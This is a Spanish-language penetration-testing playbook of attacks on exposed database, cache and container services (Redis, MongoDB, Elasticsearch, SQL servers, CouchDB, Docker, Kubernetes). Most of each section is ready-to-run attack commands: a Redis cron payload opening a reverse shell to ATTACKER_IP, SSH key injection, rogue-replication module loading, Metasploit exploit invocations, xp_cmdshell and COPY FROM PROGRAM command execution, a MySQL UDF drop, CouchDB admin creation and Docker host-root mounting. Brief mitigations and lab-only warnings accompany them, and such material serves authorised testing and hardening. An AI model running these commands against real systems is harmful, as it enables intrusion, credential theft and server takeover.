---
tags: [pentest, redis, mongodb, elasticsearch, sql, databases, cve]
---

# 04 - Bases de Datos, Cachés e Infraestructura

Playbooks para Redis, Memcached, MongoDB, Elasticsearch, SQL, CouchDB, Docker/Kubernetes.

---

## Redis (6379/TCP)

### Sin autenticación / `protected-mode no` — Config insegura
- **Detección:**
```sh
nmap -p6379 -sV --script redis-info TARGET
redis-cli -h TARGET PING
redis-cli -h TARGET INFO server
redis-cli -h TARGET CONFIG GET dir
```
- **Exfiltración / lectura:**
```sh
redis-cli -h TARGET KEYS '*'
redis-cli -h TARGET GET clave
redis-cli -h TARGET --scan --pattern '*pass*'
```
- **RCE vía `CONFIG SET` + cron (lab propio, Redis suele correr como `redis` pero en algunos labs como root):**
```sh
redis-cli -h TARGET CONFIG SET dir /var/spool/cron
redis-cli -h TARGET CONFIG SET dbfilename root
redis-cli -h TARGET SET payload "\n* * * * * /bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'\n"
redis-cli -h TARGET SAVE
```
- **RCE vía SSH authorized_keys (si `dir` apunta a `/root/.ssh` y permisos lo permiten):**
```sh
echo 'ssh-ed25519 AAAA... REDACTED' > /tmp/key.pub
cat /tmp/key.pub | redis-cli -h TARGET -x SET sshkey
redis-cli -h TARGET CONFIG SET dir /root/.ssh
redis-cli -h TARGET CONFIG SET dbfilename authorized_keys
redis-cli -h TARGET SAVE
ssh -i id_ed25519 root@TARGET
```
- **RCE vía replicación maestro/esclavo + `MODULE LOAD` (Redis 4.x–7.x, sin necesidad de root):**
```sh
# 1) Servidor falso de replicación en ATTACKER_IP que sirve un módulo .so malicioso
# 2) En Redis objetivo:
redis-cli -h TARGET SLAVEOF ATTACKER_IP 6379   # o REPLICAOF
redis-cli -h TARGET MODULE LOAD /tmp/exp.so
redis-cli -h TARGET SYSTEM.EXEC 'id'
```
> Usar únicamente módulos de prueba propios en laboratorio aislado.
- **Mitigación:** `requirepass` fuerte, `protected-mode yes`, `bind 127.0.0.1`, `rename-command CONFIG ""`, `rename-command MODULE ""`, no ejecutar como root, firewall.

### CVE-2022-0543 — Lua sandbox escape (Debian/Ubuntu Redis)
- **Versiones:** Redis < **5.0.14** / < **6.0.16** empaquetado por Debian/Ubuntu (expone `package.loadlib`)
- **Vector:** `EVAL` carga `liblua5.2.so` y ejecuta `system()`.
```sh
redis-cli -h TARGET EVAL 'local lib = package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.2.so.0", "luaopen_package"); ...' 0
```
```msf
use exploit/linux/redis/redis_debian_sandbox_escape
set RHOSTS TARGET
set LHOST ATTACKER_IP
run
```
- **Mitigación:** actualizar paquete del distro; deshabilitar `EVAL`/`EVALSHA` con `rename-command`.

---

## Memcached (11211/TCP y UDP)

```sh
echo -e 'stats\nversion\r\nquit' | nc TARGET 11211
echo -e 'stats items\r\nstats cachedump 1 0\r\nquit' | nc TARGET 11211
nmap -sU -p11211 --script memcached-info TARGET
```
- **CVE-2018-1000115:** UDP habilitado por defecto < 1.5.36 → amplificación DDoS (abuso, **no ejecutar**).
- **Mitigación:** `-l 127.0.0.1`, `-U 0` (desactivar UDP), SASL, firewall.

---

## MongoDB (27017/TCP)

```sh
nmap -p27017 -sV --script mongodb-info,mongodb-databases TARGET
mongosh --host TARGET --eval 'db.runCommand({buildInfo:1})'
mongosh --host TARGET --eval 'db.adminCommand({listDatabases:1})'
```
- **Versiones comunes sin auth:** MongoDB ≤ 3.6 con `bindIp: 0.0.0.0` y `authorization: disabled` (muy común en Docker).
- **Impacto:** lectura/modificación/borrado de bases, volcado completo (`mongodump --host TARGET --out loot/`), creación de usuario admin.
- **Mitigación:** `authorization: enabled`, `bindIp: 127.0.0.1`, `authSource=admin`, TLS, firewall.

---

## Elasticsearch / OpenSearch (9200/TCP)

```sh
curl -i http://TARGET:9200/
curl -s http://TARGET:9200/_cat/indices?v
curl -s http://TARGET:9200/_search?pretty | head -60
nmap -p9200 --script elasticsearch-info TARGET
```
- **CVE-2014-3120 (ES 1.2):** script dinámico sin sandbox → MVEL RCE.
- **CVE-2015-1427 (ES 1.3.x–1.4.x):** Groovy sandbox escape → RCE.
```msf
use exploit/linux/elasticsearch/elasticsearch_dynamic_script_exec
set RHOSTS TARGET
run
```
- **Mitigación:** actualizar ≥ 8.x, `xpack.security.enabled: true`, deshabilitar scripts dinámicos, no exponer 9200.

---

## PostgreSQL (5432/TCP)

```sh
nmap -p5432 -sV --script pgsql-brute,pgsql-info TARGET
psql -h TARGET -U postgres -c 'SELECT version();'
psql -h TARGET -U USER -d DB
```
- **Config insegura:** `trust` en `pg_hba.conf` o contraseña `postgres`/`password`.
- **CVE-2019-9193 (superuser):** `COPY ... TO PROGRAM` → ejecución de comandos:
```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;
```
- **Mitigación:** `scram-sha-256` en `pg_hba.conf`, no superuser para apps, restringir `COPY PROGRAM`, firewall.

---

## MySQL / MariaDB (3306/TCP)

```sh
nmap -p3306 -sV --script mysql-info,mysql-empty-password,mysql-enum,mysql-brute TARGET
mysql -h TARGET -u root
mysql -h TARGET -u USER -p -e 'SHOW DATABASES; SELECT user,host FROM mysql.user;'
```
- **RCE clásico (requiere `FILE` + `CREATE FUNCTION` + `secure_file_priv=''`):**
```sql
SELECT '<shared library hex>' INTO DUMPFILE '/usr/lib/mysql/plugin/udf.so';
CREATE FUNCTION sys_exec RETURNS int SONAME 'udf.so';
SELECT sys_exec('id');
```
- **Mitigación:** `secure_file_priv` restringido, sin `FILE`/`SUPER` para apps, contraseñas fuertes, no exponer 3306.

---

## MSSQL (1433/TCP)

```sh
nmap -p1433 -sV --script ms-sql-info,ms-sql-empty-password,ms-sql-brute TARGET
mssqlclient.py USER:PASSWORD@TARGET -windows-auth
```
```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```
```msf
use exploit/windows/mssql/mssql_payload
set RHOSTS TARGET
set USERNAME sa
set PASSWORD REDACTED
run
```
- **Mitigación:** deshabilitar `xp_cmdshell`, `sa` deshabilitado con contraseña larga, cifrado TLS, firewall.

---

## CouchDB (5984/TCP)

- **Versiones:** < **1.7.2** / < **2.1.1**
- **CVE-2017-12635** (JSON duplicado → crear usuario admin) + **CVE-2017-12636** (RCE vía `_config` query_server)
```sh
curl -i http://TARGET:5984/
curl -i -X PUT http://TARGET:5984/_users/org.couchdb.user:pwn \
  -H 'Content-Type: application/json' \
  -d '{"type":"user","name":"pwn","roles":["_admin"],"roles":[],"password":"REDACTED"}'
```
```msf
use exploit/couchdb/couchdb_exec    # verificar nombre exacto en versión instalada
```
- **Mitigación:** actualizar ≥ 3.x, `require_valid_user = true`, enlazar a localhost.

---

## RabbitMQ (5672 / 15672)

```sh
curl -i -u guest:guest http://TARGET:15672/api/overview
curl -i -u guest:guest http://TARGET:15672/api/users
```
- `guest:guest` solo debería funcionar en localhost; en versiones mal configuradas funciona remoto.
- **Mitigación:** eliminar `guest` o restringir `loopback_users`, TLS, firewall.

---

## Apache Solr (8983/TCP)

```sh
curl -i http://TARGET:8983/solr/admin/cores?action=STATUS
```
- **CVE-2017-12629:** XXE + `RunExecutableListener` en Config API (< 7.1) → RCE.
- **Mitigación:** actualizar ≥ 8.x/9.x, autenticación + firewall, deshabilitar `RunExecutableListener`.

---

## Docker API (2375/TCP) y Kubernetes

```sh
curl -i http://TARGET:2375/version
curl -i http://TARGET:2375/containers/json
# RCE inmediato montando el root del host:
docker -H tcp://TARGET:2375 run --rm -v /:/host alpine chroot /host id
```
```sh
# Kubernetes API sin auth
kubectl --server=http://TARGET:8080 get pods -A
kubectl --server=https://TARGET:6443 --insecure-skip-tls-verify get secrets -A
# Kubelet 10250 anonymous-auth
curl -k https://TARGET:10250/pods
```
- **Mitigación:** Docker TLS mutuo + socket Unix; Kubernetes RBAC, `anonymous-auth=false`, autenticación OIDC, NetworkPolicies.

Ver [[25-SERVICIOS-VULNERABLES/01 - Tabla Maestra|Tabla Maestra]] y [[24-COMANDS/07 - Docker Git y Productividad|Docker]].
